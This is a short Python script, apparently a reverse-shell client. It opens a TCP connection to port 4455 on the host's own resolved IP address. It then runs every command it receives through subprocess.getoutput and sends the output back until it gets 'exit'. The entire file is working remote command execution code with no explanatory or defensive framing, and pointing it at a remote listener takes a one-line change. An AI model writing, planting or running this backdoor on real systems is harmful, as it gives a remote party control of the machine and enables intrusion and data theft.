import socket
import subprocess

host = socket.gethostbyname(socket.gethostname())
port  = 4455

client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect((host, port))


while True:
    command = client.recv(1024).decode('utf-8')
    
    
    if command == "exit":
        break
    
    try:
        result = subprocess.getoutput(command)
    except Exception as e:
        result = str(e)
        
    client.send(result.encode('utf-8'))
    


client.close()
